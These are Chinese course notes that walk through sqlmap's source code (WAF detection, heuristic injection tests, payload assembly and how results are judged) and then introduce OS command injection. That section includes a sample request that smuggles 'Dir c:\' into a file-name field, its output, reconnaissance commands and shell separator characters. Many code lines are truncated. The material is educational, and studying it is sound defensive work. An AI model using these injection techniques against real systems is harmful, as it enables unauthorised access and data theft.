2. 用定义好的参数**配置请求信息**；
3. 用 **`Connect.getPage` 函数获得目标页面的内容**——这就获得了计算页面相似度所需的第一个参数，即**用易于引起 WAF 拦截的 payload 获取到的页面响应内容**。

> [!warning] 关键细节：`getRatioValue=True` 时返回的是**元组**
> 由于传入参数 `getRatioValue` 为 `True`，函数会进入 `if` 分支**返回两个 comparison 的运行结果**，所以 `queryPage` 返回的是一个**元组类型**，即 **`(comparison1, comparison2)`**。

**最终的 WAF 判定公式（原文原样）**：

```text
retVal = request.querypage()[1] or 0 < IPS_WAF_CHECK_RATIO
```

即 **`retVal = comparison2 or 0 < 0.5`**。

> [!warning] 易错点：`comparison2 or 0` 的用意
> 原文特别强调：**"你需要特别注意这里的 `comparison2 or 0`，这是因为 comparison 函数有可能会返回 `None`，这时候就会将 `0` 作为 retVal 的值。"**
> → **`None` 被折算成 0，而 `0 < 0.5` 为真 ⇒ 判定为"存在 WAF"**。这是"宁可错判有 WAF，也不错放"的保守设计。

#### `comparison` 函数（p200）

```python
def comparison(page, headers, code=None, getRatioValue=False, pageLength=None):
   _ = _adjust(_comparison(page, headers, code, getRatioValue, pageLength), ge
   return _
```

**结构**：`comparison` = **`_adjust(_comparison(...), getRatioValue)`** —— 先由 `_comparison` 算出原始值，再由 `_adjust` 做后处理。

#### `_comparison` 函数（p200-p203）

```python
def _comparison(page, headers, code, getRatioValue, pageLength):
# ...
# 当 page 和 pagelength 信息都没有时，返回None。
   if page is None and pageLength is None:
       return None
# ...
# 如果使用者利用了-string/-not-string/-regexp等参数配置了特征文本，那么程序就会使用用户指定
   if any((conf.string, conf.notString, conf.regexp)):
       rawResponse = "%s%s" % (listToStrValue(_ for _ in headers.headers if no
       if conf.string:
           return conf.string in rawResponse
       if conf.notString:
           if conf.notString in rawResponse:
               return False
# ...
       if conf.regexp:
           return re.search(conf.regexp, rawResponse, re.I | re.M) is not None
# 如果使用者配置了code信息，那么就会判断设置的code是否和返回的code一致，若一致就返回1，否则返回
   if conf.code:
       return conf.code == code
```

##### 分支 1：用户已配置判定特征 → 直接返回结果（不做相似度计算）

| 用户配置 | 判定 |
|---|---|
| `conf.string`（`--string`） | `conf.string in rawResponse` |
| `conf.notString`（`--not-string`） | 若 `conf.notString in rawResponse` → `False` |
| `conf.regexp`（`--regexp`） | `re.search(conf.regexp, rawResponse, re.I \| re.M) is not None` |
| `conf.code`（`--code`） | `conf.code == code` |

> [!note] 原文结论
> **"如果使用者配置了响应的参数，那么 `_comparison` 函数就会将该参数和获取到的实际响应内容进行比较，直接返回比较的结果。"**

##### 分支 2：未配置 → 用 `difflib.SequenceMatcher` 计算页面相似比

```python
   seqMatcher = threadData.seqMatcher
# 将之前测试目标的连通性时获取到的标准响应内容放入到比较函数中，这样只需要再把使用payload之后获
   seqMatcher.set_seq1(kb.pageTemplate)
# 当响应为系统的报错信息后，这样比较页面相似度就没有意义，所以返回None。
   if page:
       if kb.errorIsNone and (wasLastResponseDBMSError() or wasLastResponseHTT
           if not (wasLastResponseHTTPError() and getLastRequestHTTPError() in
               return None
# 当配置中没有设置空连接时，需要删除页面中的动态内容，否则会影响页面相似度的计算。
       if not kb.nullConnection:
           page = removeDynamicContent(page)
  seqMatcher.set_seq1(removeDynamicContent(kb.pageTemplate))
       if not pageLength:
           pageLength = len(page)
# 当配置中设置空连接后，系统就不会获得页面的响应内容，而仅仅获得响应的长度，这时候就需要根据响应长
   if kb.nullConnection and pageLength:
       if not seqMatcher.a:
           errMsg = "problem occurred while retrieving original page content "
           errMsg += "which prevents sqlmap from continuation. Please rerun, "
           errMsg += "and if the problem persists turn off any optimization sw
           raise SqlmapNoneDataException(errMsg)
# 此处的seqMatcher.a，就是之前放入到比较函数中的标准页面响应。
       ratio = 1. * pageLength / len(seqMatcher.a)
       if ratio > 1.:
           ratio = 1. / ratio
```

| 步骤 | 作用 |
|---|---|
| `seqMatcher.set_seq1(kb.pageTemplate)` | 把**测试连通性时获取的标准响应**放入比较函数作为基准 |
| `kb.errorIsNone and (DBMSError or HTTPError)` → `return None` | **响应是系统报错信息时，比较页面相似度没有意义**，直接返回 `None` |
| `removeDynamicContent(page)` | **删除页面中的动态内容**（否则会影响相似度计算） |
| `kb.nullConnection and pageLength` 分支 | **空连接模式**：只取响应长度，`ratio = 长度比`，`>1` 则取倒数 |

> [!note] 空连接（nullConnection）的价值
> 空连接模式下**不获取完整页面响应内容，仅获取响应长度**——用长度比代替内容比，**可以大大提高执行效率**。

##### 分支 3：按内容比较（核心）

```python
   else:
       if isinstance(seqMatcher.a, six.binary_type) and isinstance(page, six.t
           page = getBytes(page, kb.pageEncoding or DEFAULT_PAGE_ENCODING, "ig
       elif isinstance(seqMatcher.a, six.text_type) and isinstance(page, six.b
           seqMatcher.a = getBytes(seqMatcher.a, kb.pageEncoding or DEFAULT_PA
# 转化之后，当使用payload获取到的响应和标准响应有一个不存在，就无法比较页面相似度，返回None。
       if any(_ is None for _ in (page, seqMatcher.a)):
           return None
# 当它们都存在且相等时，内容完全一致，页面相似度为1。
       elif seqMatcher.a and page and seqMatcher.a == page:
           ratio = 1.
# 当无法根据页面内容来计算页面相似度时，会选择用其他方法计算页面相似度。
       elif kb.skipSeqMatcher or seqMatcher.a and page and any(len(_) > MAX_DI
           if not page or not seqMatcher.a:
               return float(seqMatcher.a == page)
           else:
               ratio = 1. * len(seqMatcher.a) / len(page)
               if ratio > 1:
                   ratio = 1. / ratio
       else:
           seq1, seq2 = None, None
# 当配置中设置根据页面的标题比较时，会进入到下面的语句中。
           if conf.titles:
               seq1 = extractRegexResult(HTML_TITLE_REGEX, seqMatcher.a)
               seq2 = extractRegexResult(HTML_TITLE_REGEX, page)
           else:
# 当配置中设置有仅比较文本内容时，就会利用`getFilteredPageContent`来提取其中的文本信息。
               seq1 = getFilteredPageContent(seqMatcher.a, True) if conf.textO
               seq2 = getFilteredPageContent(page, True) if conf.textOnly else
# 当在上述操作中获得的seq1或者seq2的值为None时，就无法判断页面相似度，返回 None。
           if seq1 is None or seq2 is None:
               return None
           seq1 = seq1.replace(REFLECTED_VALUE_MARKER, "")
           seq2 = seq2.replace(REFLECTED_VALUE_MARKER, "")
# ...
# 将它们计算出一个哈希元组，并在缓存中查找是否存在这个元组，如果存在则无需再次计算，否则需要计算出
           else:
               key = (hash(seq1), hash(seq2))
           seqMatcher.set_seq1(seq1)
           seqMatcher.set_seq2(seq2)
           if key in kb.cache.comparison:
               ratio = kb.cache.comparison[key]
           else:
               ratio = round(seqMatcher.quick_ratio() if not kb.heavilyDynamic
           if key:
               kb.cache.comparison[key] = ratio
# ...
# 最后会返回页面相似度的值。
   if getRatioValue:
       return ratio
```

**相似度计算的四种路径（本讲最重要的一张表）**：

| 优先级 | 条件 | ratio 计算方式 |
|---|---|---|
| ① | `page` 或 `seqMatcher.a` 为 `None` | `return None` |
| ② | 两者**完全相等** | `ratio = 1.` |
| ③ | `kb.skipSeqMatcher` 或**页面过长**（`len(_) > MAX_DIFFLIB_...`） | 退化为**长度比**：`ratio = len(seqMatcher.a) / len(page)`，`>1` 取倒数 |
| ④ | 常规 | 按配置提取序列后用 `SequenceMatcher`：`quick_ratio()`（非 `heavilyDynamic`）或 `ratio()`（`heavilyDynamic`） |

**序列提取的两种配置**：

| 配置 | 提取方式 |
|---|---|
| `conf.titles` | 用 **`HTML_TITLE_REGEX`** 只提取**页面标题**比较 |
| `conf.textOnly` | 用 **`getFilteredPageContent(..., True)`** 只提取**纯文本**比较 |
| 默认 | 用完整 page 内容 |

> [!warning] 高频考点：`REFLECTED_VALUE_MARKER` 为什么要被删掉
> **场景**：当页面将输入的参数显示在页面上时，**payload 会回显在页面上**，这些回显的 payload 显然会影响页面相似度的计算。
> **解决**：在之前 `queryPage` 的函数中，参数 **`removeReflection` 的值被设置为 `True`**，所以 sqlmap 在获取页面的时候，**会将 payload 的值替换为 `REFLECTED_VALUE_MARKER` 的值**；随后 `_comparison` 中执行
> `seq1 = seq1.replace(REFLECTED_VALUE_MARKER, "")` / `seq2 = seq2.replace(REFLECTED_VALUE_MARKER, "")`
> **去除页面内容中的 `REFLECTED_VALUE_MARKER`，防止它的存在影响页面相似度的判断。**

**缓存优化**：计算出 `key = (hash(seq1), hash(seq2))`，**在 `kb.cache.comparison` 中查找是否存在这个元组，如果存在则无需再次计算**。

#### `_adjust` 函数（p203）

```python
def _adjust(condition, getRatioValue):
   if not any((conf.string, conf.notString, conf.regexp, conf.code)):
       retVal = not condition if kb.negativeLogic and condition is not None an
   else:
       retVal = condition if not getRatioValue else (MAX_RATIO if condition el
   return retVal
```

**作用**：对获取到的页面相似度做一些处理，获取最终的页面相似度的值。

> [!note] 一句话直觉（原文 p203）
> **"如果 sqlmap 携带了攻击的载荷，但是响应内容和没有攻击载荷的 sqlmap 是相同的，就可以判定出目标应用不存在 waf。"**
> 即：**带 payload 与不带 payload 的响应越像 ⇒ 越可能没有 WAF**。

#### 回到 `start`：空连接检测（p204）

```python
if conf.nullConnection:
   checkNullConnection()
```

**含义**：如果配置了空连接，**在与标准响应进行比较的环节，就不再需要获得完整的页面响应内容，仅仅需要获得页面响应内容的长度**，将它的长度和标准响应页面的长度进行比较，就能获得页面相似度。

做完这些后，sqlmap 就进入下一阶段——**注入点检测阶段**（第 17 讲内容）。

#### 总结与思考题（p204-p205）

**本讲脉络**：
1. 回顾 `checkWaf` → 找到计算页面相似度的函数 **`Request.queryPage`**；
2. 进入函数内部：它先**配置请求参数**，再**发送请求**，获取页面内容后传给 **`comparison` 函数**比较；
3. `comparison` 会**根据用户配置的不同情况采用不同的页面相似度算法**；
4. **值得注意的是**，该函数会在比较两个页面的内容时**删掉其中的 payload 内容**，避免存在影响计算结果的因素。

> [!question] 思考题（原文）
> sqlmap 的页面相似度算法有什么值得改进的地方吗？

> [!note] 留言观点（读者 clay，p205）
> **"对 WAF 的检测可以搜集一些国内外 WAF 的常见特征吧，比如长亭雷池、安全狗、FortiWeb 等，这些响应包里都会有强特征。"**
> → 这是"**特征库匹配**"路线，与"**页面相似度**"路线互补：前者快而准（命中已知 WAF），后者通用（能发现未知 WAF）。

---

### 17 自动化注入神器（四）：sqlmap 的核心功能解析（p206）

> [!tip] 本讲定位
> **SQL 注入测试阶段的完整流程**：① 检测有哪些注入点 → ② 对这些注入点逐一发送合适的 payload → ③ 检测注入是否成功 → ④ 将注入点存储下来并输出。
> 原文称 `checkSqlInjection` 是 **"sqlmap 最核心的函数，没有之一"**。
> 本讲是 sqlmap 四讲的收官，也是"机器如何复现人手工注入"的答案。

#### 注入点检测（p207）

**目的**：在 SQL 正式注入测试之前，sqlmap 会对每个目标的参数进行过滤，**将那些非动态的、不存在注入可能的参数剔除掉**，留下可能的注入点。**这样 sqlmap 仅需要对这些可能的注入点进行正式的注入测试即可**（提高运行效率）。

#### 动态参数检测（p207）

```python
# sqlmap首先对所有可用于注入测试的参数进行简单的优先级排序。
  parameters = list(conf.parameters.keys())
# 定义测试列表的顺序。（从后到前）
  orderList = (PLACE.CUSTOM_POST, PLACE.CUSTOM_HEADER, PLACE.URI, PLACE.POST, 
# 对测试参数排好序之后，系统开始对参数进行过滤操作。
  proceed = True
  for place in parameters:
      skip = # ...
      if skip:
          continue
      if place not in conf.paramDict:
          continue
      paramDict = conf.paramDict[place]
      paramType = conf.method if conf.method not in (None, HTTPMETHOD.GET, HTT
# ...
      for parameter, value in paramDict.items():
          if not proceed:
              break
# 经过过滤，将该参数加入到测试过的参数中，防止重复测试。
          kb.testedParams.add(paramKey)
```

**三步**：
1. **优先级排序**：`orderList = (PLACE.CUSTOM_POST, PLACE.CUSTOM_HEADER, PLACE.URI, PLACE.POST, ...)`（原文注释"从后到前"）；
2. **按用户配置过滤**：系统会**根据用户的配置信息**对这些参数进行过滤操作；
3. **去重**：过滤后把该参数加入 `kb.testedParams`，**防止重复测试**。

> [!note] 关键示例（原文 p207）
> **"例如，当用户配置的检测 level 小于 2 时，那么系统就会跳过对 cookie 参数的检测过程。"**
> → 这与第 14 讲 `boundaries.xml` 的 `<level>` 语义（1=Always <100 requests … 5=>1000 requests）一脉相承：**level 决定覆盖面，也决定请求成本**。

#### 启发式注入测试（p208-p212）

```python
if testSqlInj:
# 开始注入测试
   try:
# ...
# 进入启发式注入测试。
       check = heuristicCheckSqlInjection(place, parameter)
# 当启发式注入测试失败，就跳过该参数。
       if check != HEURISTIC_TEST.POSITIVE:
           if conf.smart or (kb.ignoreCasted and check == HEURISTIC_TEST.CASTE
# ... 
              continue
# ...
# 通过启发式注入测试后，就会进入到SQL注入测试阶段。
       injection = checkSqlInjection(place, parameter, value)
```

**作用**：**为了提高注入测试的效率，系统会过滤一些注入成功率较低的注入点**，这需要先做启发式注入测试。

###### `heuristicCheckSqlInjection` 实现（p208-p210）

```python
def heuristicCheckSqlInjection(place, parameter):
# 如果配置中设置了跳过启发式注入测试，就返回结果None，当使用者没有特殊配置conf.start这个配置项
   if conf.skipHeuristics:
       return None
# 初始化参数，并根据用户设置的偏好制作payload。
   origValue = conf.paramDict[place][parameter]
   paramType = conf.method if conf.method not in (None, HTTPMETHOD.GET, HTTPME
   prefix = ""
   suffix = ""
   randStr = ""
   if conf.prefix or conf.suffix:
       if conf.prefix:
           prefix = conf.prefix
       if conf.suffix:
           suffix = conf.suffix
   while randStr.count('\'') != 1 or randStr.count('\"') != 1:
       randStr = randomStr(length=10, alphabet=HEURISTIC_CHECK_ALPHABET)
   kb.heuristicMode = True
   payload = "%s%s%s" % (prefix, randStr, suffix)
   payload = agent.payload(place, parameter, newValue=payload)
# 利用payload 请求目标页面的响应内容。
   page, _, _ = Request.queryPage(payload, place, content=True, raise404=False)
   kb.heuristicPage = page
   kb.heuristicMode = False
```

**payload 构造要点**：
- 随机串长度为 **10**，字母表为 **`HEURISTIC_CHECK_ALPHABET`**；
- **`while randStr.count('\'') != 1 or randStr.count('\"') != 1`** —— 循环直到随机串中**恰好包含一个单引号和一个双引号**；
- 最终 `payload = prefix + randStr + suffix`，再经 `agent.payload()` 装配。

> [!note] 为什么要求"恰好一个单引号 + 一个双引号"
> 这正是启发式测试的精髓：**用引号去"戳"SQL 语句，看它会不会因为引号未闭合而报错**。
> 单引号戳单引号包裹的字段，双引号戳双引号包裹的字段——一次请求同时覆盖两种包裹方式。

**结果判定（p209-p210）**：

```python
# 检测请求目标的响应中是否有数据库错误。
  parseFilePaths(page)
  result = wasLastResponseDBMSError()
  infoMsg = "heuristic (basic) test shows that %sparameter '%s' might " % ("%s
# 检测page中是否有。
  def _(page):
      return any(_ in (page or "") for _ in FORMAT_EXCEPTION_STRINGS)
  casting = _(page) and not _(kb.originalPage)
```

| 变量 | 含义 |
|---|---|
| `result` | **`wasLastResponseDBMSError()`** —— 响应中是否有**数据库报错信息** |
| `casting` | 响应中是否出现 **`FORMAT_EXCEPTION_STRINGS`**（定义在 `sqlmap/lib/core/settings.py`）中定义的**类型转换错误信息**，且原始页面（`kb.originalPage`）中没有 |

**三种启发式结果（原文 p211）**：

| 结果 | 含义 | 处理 |
|---|---|---|
| **阳性（POSITIVE）** | **该参数大概率可以注入** | 继续进入 `checkSqlInjection` |
| **类型转换（CASTED）** | **大概率不可以注入**（参数被强制类型转换） | 若 `conf.smart` 或 `kb.ignoreCasted` → **`continue` 跳过** |
| **阴性（NEGATIVE）** | 大概率不可以注入 | 跳过 |

> [!note] 判定核心（原文 p211）
> **"想要判断是否可以注入，只需要判断有无数据库报错信息就可以了，有的话就认为该参数可注入，否则就认为不可注入。"**

**类型转换（casting）时 sqlmap 给出的平台示例（原文原样）**：

```python
   if casting:
       errMsg = "possible %s casting detected (e.g. '" % ("integer" if origVal
       platform = conf.url.split('.')[-1].lower()
       if platform == WEB_PLATFORM.ASP:
           errMsg += "%s=CInt(request.querystring(\"%s\"))" % (parameter, para
       elif platform == WEB_PLATFORM.ASPX:
           errMsg += "int.TryParse(Request.QueryString[\"%s\"], out %s)" % (pa
       elif platform == WEB_PLATFORM.JSP:
           errMsg += "%s=Integer.parseInt(request.getParameter(\"%s\"))" % (pa
       else:
           errMsg += "$%s=intval($_REQUEST[\"%s\"])" % (parameter, parameter)
       errMsg += "') at the back-end web application"
```

| 平台 | 类型转换写法（sqlmap 提示的示例） |
|---|---|
| **ASP** | `%s=CInt(request.querystring("%s"))` |
| **ASPX** | `int.TryParse(Request.QueryString["%s"], out %s)` |
| **JSP** | `%s=Integer.parseInt(request.getParameter("%s"))` |
| **其它（PHP）** | `$%s=intval($_REQUEST["%s"])` |

> [!warning] 为什么"类型转换"要单独判定
> 若后端对参数做了 `intval` / `parseInt` 之类的强制类型转换，那么**引号类 payload 根本进不了 SQL**，继续测是纯浪费。sqlmap 会提示并询问 **"do you want to skip those kind of cases (and save scanning time)?"**（默认 `Y` when `conf.multipleTargets`）。

**数据库报错时的提示**：

```python
   elif result:
       infoMsg += "be injectable"
       if Backend.getErrorParsedDBMSes():
           infoMsg += " (possible DBMS: '%s')" % Format.getErrorParsedDBMSes()
       logger.info(infoMsg)
   else:
       infoMsg += "not be injectable"
       logger.warn(infoMsg)
```

###### 顺带做的两件"不属于它"的事：XSS 与文件包含检测（p211-p212）

```python
# 更换payload，检测xss以及文件包含。
randStr1, randStr2 = randomStr(NON_SQLI_CHECK_PREFIX_SUFFIX_LENGTH), randomStr(
value = "%s%s%s" % (randStr1, DUMMY_NON_SQLI_CHECK_APPENDIX, randStr2)
payload = "%s%s%s" % (prefix, "'%s" % value, suffix)
payload = agent.payload(place, parameter, newValue=payload)
page, _, _ = Request.queryPage(payload, place, content=True, raise404=False)
paramType = conf.method if conf.method not in (None, HTTPMETHOD.GET, HTTPMETHOD
# 进行xss检测。
if value.upper() in (page or "").upper():
   infoMsg = "heuristic (XSS) test shows that %sparameter '%s' might be vulner
   logger.info(infoMsg)
   if conf.beep:
       beep()
# 进行文件包含检测。
for match in re.finditer(FI_ERROR_REGEX, page or ""):
   if randStr1.lower() in match.group(0).lower():
       infoMsg = "heuristic (FI) test shows that %sparameter '%s' might be vul
       logger.info(infoMsg)
       if conf.beep:
           beep()
       break
kb.disableHtmlDecoding = False
kb.heuristicMode = False
return kb.heuristicTest
```

| 顺带检测 | 判定条件 |
|---|---|
| **XSS** | **`value.upper() in (page or "").upper()`** —— 提交的随机串被原样回显到页面（大小写不敏感） |
| **文件包含（FI）** | 用 **`FI_ERROR_REGEX`** 在页面中正则匹配，且**匹配内容里包含 `randStr1`** |

> [!note] 设计启示
> 一次请求同时产出 SQL 注入、**XSS**、文件包含三条线索——**"把每个请求的价值榨干"**是自动化工具的重要工程思路。

最终的检测结果都会保存在全局变量 **`kb`** 中（即第 14 讲介绍的 `kb = AttribDict()`）。

#### `checkSqlInjection` 函数（p212-p216）

**职责**：实现注入检测的核心功能，包括**布尔注入、联合注入、报错注入、堆注入**等检测。

###### 第一步：按参数类型选择 boundary（闭合方式）

```python
def checkSqlInjection(place, parameter, value):
# 根据参数的类型选择 boundary 。
   injection = InjectionDict()
   threadData = getCurrentThreadData()
   if isDigit(value):
       kb.cache.intBoundaries = kb.cache.intBoundaries or sorted(copy.deepcopy
       boundaries = kb.cache.intBoundaries
   elif value.isalpha():
       kb.cache.alphaBoundaries = kb.cache.alphaBoundaries or sorted(copy.deep
       boundaries = kb.cache.alphaBoundaries
   else:
       boundaries = conf.boundaries
```

| 参数值类型 | 使用的 boundaries |
|---|---|
| 数字（`isDigit(value)`） | `kb.cache.intBoundaries`（排序后缓存） |
| 纯字母（`value.isalpha()`） | `kb.cache.alphaBoundaries`（排序后缓存） |
| 其它 | `conf.boundaries` |

###### 第二步：探测目标数据库类型

**为什么**：**payload 的选择和数据库的类型有很大的关系**，所以 sqlmap 在构造 payload 前会先尝试探测目标数据库的类型。

```python
# 判断是否配置数据库类型。
if conf.dbms is None:
# 探测目标数据库类型。
   if not injection.dbms and PAYLOAD.TECHNIQUE.BOOLEAN in injection.data:
       if not Backend.getIdentifiedDbms() and kb.heuristicDbms is None and not
           kb.heuristicDbms = heuristicCheckDbms(injection)
# 根据探测结果输出提示信息。
   if kb.reduceTests is None and not conf.testFilter and (intersect(Backend.ge
       msg = "it looks like the back-end DBMS is '%s'. " % (Format.getErrorPar
       msg += "Do you want to skip test payloads specific for other DBMSes? [Y
       kb.reduceTests = (Backend.getErrorParsedDBMSes() or [kb.heuristicDbms])
```

- **若用户已指定 `conf.dbms`** → 无需探测，用指定类型即可；
- **否则**用 **`heuristicCheckDbms(injection)`** 判断——**方法是发送一些 payload 给测试目标，然后根据获得的响应判断数据库的类型**；
- 探测出类型后会询问是否**跳过其他 DBMS 专属 payload**（`kb.reduceTests`，直接砍掉大量无用请求）。

###### 第三步：挑选并构造 payload

**联合查询的特殊配置**：

```python
# 配置联合查询的信息。
if stype == PAYLOAD.TECHNIQUE.UNION:
   configUnion(test.request.char)
   if "[CHAR]" in title:
       if conf.uChar is None:
           continue
       else:
           title = title.replace("[CHAR]", conf.uChar)
```

**按用户指定技术过滤**：

```python
# 用户指定了测试方法的配置。
if conf.technique and isinstance(conf.technique, list) and stype not in conf.te
   debugMsg = "skipping test '%s' because user " % title
   debugMsg += "specified testing of only "
   debugMsg += "%s techniques" % " & ".join(PAYLOAD.SQLINJECTION[_] for _ in c
   logger.debug(debugMsg)
   continue
```

**payload 装配（prefix / suffix / comment 三段拼接）**：

```python
# 对payload去重。
if fstPayload:
   boundPayload = agent.prefixQuery(fstPayload, prefix, where, clause)
   boundPayload = agent.suffixQuery(boundPayload, comment, suffix, where)
   reqPayload = agent.payload(place, parameter, newValue=boundPayload, where=w
```

> [!note] 对照第 14 讲
> 这正是 `boundaries.xml` 注释所说：*"How to prepend and append to the test `' <payload><comment> '` string"*——
> **`prefix` + `payload` + `comment` + `suffix`** 的完整装配在这里落地。

###### 第四步：四种注入方法的执行与判定（p214-p216）

```python
# 布尔注入
if method == PAYLOAD.METHOD.COMPARISON:
   def genCmpPayload():
       sndPayload = agent.cleanupPayload(test.response.comparison, origValue=v
# ...
# 报错注入
elif method == PAYLOAD.METHOD.GREP:
   try:
       page, headers, _ = Request.queryPage(reqPayload, place, content=True, r
       output = extractRegexResult(check, page, re.DOTALL | re.IGNORECASE)
       output = output or extractRegexResult(check, threadData.lastHTTPError[2
# ...
# 时延注入
elif method == PAYLOAD.METHOD.TIME:
   trueResult = Request.queryPage(reqPayload, place, timeBasedCompare=True, ra
   trueCode = threadData.lastCode
# ...
# 联合注入
elif method == PAYLOAD.METHOD.UNION:
configUnion(test.request.char, test.request.columns)
```

**四种方法的判定逻辑（本讲核心表）**：

| 方法 | `PAYLOAD.METHOD` | 判定方式 |
|---|---|---|
| **布尔注入** | `COMPARISON` | 发送对照 payload（`test.response.comparison`）：**判断返回页面的相似度，如果结果为假，说明系统会根据错误结果进行不同的响应，这就意味着布尔注入是成功的** |
| **报错注入** | `GREP` | **对页面的响应结果进行正则匹配**（`extractRegexResult(check, page, re.DOTALL \| re.IGNORECASE)`，还会尝试匹配 `threadData.lastHTTPError[2]`），**判断响应中是否有报错信息，如果有就判断注入成功** |
| **时延注入** | `TIME` | 发送 **`sleep([random])`** 的请求，**判断请求时间是否大于"平均时间 + 7 × 标准差"**（注意这里的标准差是一个时间阈值），**如果大于就认为存在时延注入** |
| **联合注入** | `UNION` | 通过 **`unionTest`** 函数判断；原理可简化为：**比较联合注入得到的响应和原本内容是否一致，如果不一致，则说明存在联合注入问题** |

**关键判定代码片段（原文原样）**：

```python
# 报错注入判断注入是否成功。
page, headers, _ = Request.queryPage(reqPayload, place, content=True, raise404=
output = extractRegexResult(check, page, re.DOTALL | re.IGNORECASE)
output = output or extractRegexResult(check, threadData.lastHTTPError[2] if was
# ...
injectable = True
```

```python
falseResult = Request.queryPage(genCmpPayload(), place, raise404=False)
if not falseResult:
   # ...
   injectable = True
```

```python
if trueResult:
   if SLEEP_TIME_MARKER in reqPayload:
       falseResult = Request.queryPage(reqPayload.replace(SLEEP_TIME_MARKER, "
       if falseResult:
           continue
# ...   
       injectable = True
```

```python
reqPayload, vector = unionTest(comment, place, parameter, value, prefix, suffix
if isinstance(reqPayload, six.string_types):
   infoMsg = "%sparameter '%s' is '%s' injectable" % ("%s " % paramType if par
   logger.info(infoMsg)
   injectable = True
```

> [!warning] 高频考点：时延注入的阈值是"平均时间 + 7×标准差"
> 原文明确：**"判断请求时间是否大于'平均时间 + 7* 标准差'"**，且**"注意这里的标准差是一个时间阈值"**。
> → 用统计方式自适应网络抖动，而不是写死一个固定秒数——这是 sqlmap 能在高抖动网络下仍准确判定时延注入的关键。

#### 总结与思考题（p216-p217）

**本讲脉络**：
1. **注入点检测**——包括**动态参数的检测**以及**启发式注入测试**；**在实际注入测试过程中，只会对通过检测的参数进行注入探测**，通过这个过程筛选参数可以**提高 sqlmap 的运行效率**；
2. **真正的注入测试**——payload 的配置、**对目标数据库信息的探测**、筛选合适的 payload、实际的注入测试过程；
3. **结果判定**——完成测试后系统会根据**页面相似度**判断注入结果；**而对于不同的注入方式，sqlmap 的判断方式也是不同的**（联合注入、报错注入、时延注入、布尔注入各有判定法）。

> [!note] 到此为止，SQL 注入主线完成
> 原文 p217：**"截止到目前，你已经完成了对 SQL 注入原理、攻击方式、防御方案以及自动化注入工具 sqlmap 的学习。"**

> [!question] 思考题（原文）
> sqlmap 在实现中有什么值得改进的地方吗？

> [!note] 留言观点（读者 leslie，p217）
> **"应当会是在算法效率和资源使用方面，python 被人诟病最多的就是资源消耗。"**

> [!info] 建议复习原书图表：第 210 页 - 启发式注入测试流程图（作者自绘）
> 一句话概括：该图把启发式结果分成**阳性 / 类型转换 / 阴性**三支；
> 核心结论是**"有没有数据库报错"这一个信号就决定了后续是否投入昂贵的正式注入测试**——这是 sqlmap 控制请求成本的第一道闸门。

---

### 18 命令注入：开发的 Web 应用为什么成为了攻击者的 bash？（p217）

> [!tip] 本讲定位
> 一句话定义：**"除了可以获得网页上展示给我们的信息，还能获得它原本不打算展示给我们的信息，甚至可以在网页的服务器上运行我们想要执行的代码。"**
> 本讲是注入家族中继 **SQL注入** 之后的第二个主力：**从"操纵数据库"升级到"操纵操作系统"**。

#### 什么是命令注入（p218）

**定义**：**在仅仅需要输入数据的场合，攻击者构造数据的同时输入了恶意命令代码，而系统并未过滤掉恶意命令，使得恶意命令代码一并执行**，最终导致信息泄露或者正常数据遭到破坏。

**最常见的是操作系统命令注入**：攻击者可以使用这种注入攻击**对服务器执行操作系统命令**。例如攻击者可以执行命令 **`rm -f`** 来删除一些重要的文件。

**触发条件**：当一个 Web 应用**没有正确清理用户可控输入信息**，就可能受此漏洞影响。一旦存在，攻击者就**具有执行操作系统命令的能力**，可以**上传攻击程序，甚至获得密码信息**。

#### 示例：从文件查看功能到 `Dir c:\`（p219-p220）

**正常请求（Burp Suite 抓到的 HTTP POST）**：

```http
POST /public/doc HTTP/1.1
Host: www.example.com
[...]
Referer: http://127.0.0.1/WebGoat/attack?Screen=20
Cookie: JSESSIONID=295500AD2AAEEBEDC9DB86E34F24A0A5
Authorization: Basic T2Vbc1Q9Z3V2Tc3e=
Content-Type: application/x-www-form-urlencoded
Content-length: 33
Doc=Doc1.pdf
```

**改造后的请求**：

```http
POST /public/doc HTTP/1.1
Host: www.example.com
[...]
Referer: http://127.0.0.1/WebGoat/attack?Screen=20
Cookie: JSESSIONID=295500AD2AAEEBEDC9DB86E34F24A0A5
Authorization: Basic T2Vbc1Q9Z3V2Tc3e=
Content-Type: application/x-www-form-urlencoded
Content-length: 33

Doc=Doc1.pdf+|+Dir c:\
```

**执行结果（原文原样保留，注意是意大利语系统的输出）**：

```text
   Exec Results for 'cmd.exe /c type "C:\httpd\public\doc\"Doc=Doc1.pdf+|+Dir 
   Output...
   Il volume nell'unità C non ha etichetta.
   Numero di serie Del volume: 8E3F-4B61
   Directory of c:\
    18/10/2006 00:27 2,675 Dir_Prog.txt
    18/10/2006 00:28 3,887 Dir_ProgFile.txt
    16/11/2006 10:43
       Doc
       11/11/2006 17:25
          Documents and Settings
          25/10/2006 03:11
             I386
             14/11/2006 18:51
            h4ck3r
            30/09/2005 21:40 25,934
           OWASP1.JPG
           03/11/2006 18:29
               Prog
               18/11/2006 11:20
                   Program Files
                   16/11/2006 21:12
                       Software
                       24/10/2006 18:25
                           Setup
                           24/10/2006 23:37
                               Technologies
                               18/11/2006 11:14
                               3 File 32,496 byte
                               13 Directory 6,921,269,248 byte disponibili
                               Return code: 0
```

**关键**：实现的关键是 **`+|+Dir c:\`** 这段恶意代码，**主要利用了 `|` 这个特殊字符**。**事实上，绝大多数的命令注入都是通过特殊字符来实现的。**

#### 信息收集常用命令（p220-p221）

| 目的 | 命令 |
|---|---|
| **获取系统当前用户名** | `whoami`（Linux / Windows） |
| **获取操作系统信息** | `uname -a`（Linux） / `ver`（Windows） |
| **获取网络配置信息** | `ifconfig`（Linux） / `ipconfig /all`（Windows） |
| **获取网络连接信息** | `netstat -an`（Linux / Windows） |
| **查看运行的进程** | `ps -ef`（Linux） / `tasklist`（Windows） |

#### 特殊字符（p221-p222，高频考点）

**在 Windows 系统和基于 Unix 的系统中都有效的特殊字符**：

| 字符 | 构造 | 语义 |
|---|---|---|
| **`\|`** | `cmd1\|cmd2` | **无论 `cmd1` 是否执行成功，都会执行 `cmd2`**；含义是**将 `cmd1` 的输出作为 `cmd2` 的输入** |
| **`&`** | `cmd1&cmd2` | 与 `\|` 类似，**无论 `cmd1` 是否执行成功，都会执行 `cmd2`**；`cmd1 &` 的含义是**让命令 `cmd1` 在后台运行**，后面接 `cmd2` 会正常运行 |
| **`\|\|`** | `cmd1\|\|cmd2` | 命令操作符，**`cmd2` 在 `cmd1` 执行失败的情况下被执行** |
